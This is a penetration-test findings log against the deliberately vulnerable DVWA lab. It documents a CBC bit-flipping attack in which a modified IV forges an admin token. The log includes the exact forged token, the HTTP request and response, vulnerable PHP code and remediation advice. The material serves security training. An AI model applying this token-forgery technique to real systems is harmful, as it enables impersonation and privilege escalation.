# Findings Log — DVWA Cryptography, Security: High

## F-001 — CBC token is malleable via IV manipulation, yielding admin access
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/cryptography/source/check_token_high.php
- Timestamp: 2026-08-18T13:37:11Z
- Description: HIGH uses AES-128-CBC with a fixed IV and no integrity protection. By modifying the IV from `MTIzNDU2NzgxMjM0NTY3OA==` to `MTIzNDU2NzsxMjM0NTY3OA==`, the first plaintext block was changed from `userid:2` to `userid:1` without changing the ciphertext. The server accepted the modified token and returned admin access for Geoffery.
- Evidence:
  - Forged JSON token: `{"token":"PhQwGVA3q+T2mT+L3Pe5Vg==","iv":"MTIzNDU2NzsxMjM0NTY3OA=="}`
  - Screenshot: ![Cryptography high success](evidence/crypto-high-success.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/cryptography/source/check_token_high.php?proof=crypto-high-20260818d HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=0k8g35mso0ir9s3kac3to24nuq; security=high
Content-Type: application/json

{"token":"PhQwGVA3q+T2mT+L3Pe5Vg==","iv":"MTIzNDU2NzsxMjM0NTY3OA=="}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"status":200,"user":"Geoffery","level":"admin"}
```
- Impact: Attackers can tamper with encrypted tokens to impersonate other users, including administrators.
- Remediation: Use authenticated encryption with random IVs and reject modified ciphertext/IV pairs.
- Vulnerable code:
```php
define ("ALGO", "aes-128-cbc");
define ("IV", "1234567812345678");
...
$e = openssl_encrypt($plaintext, ALGO, KEY, OPENSSL_RAW_DATA, $iv, $tag);
...
$d = decrypt ($ciphertext, $iv);
```
- Why it is vulnerable: CBC without integrity protection is malleable; a fixed IV further simplifies deterministic manipulation.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\cryptography\source\token_library_high.php`
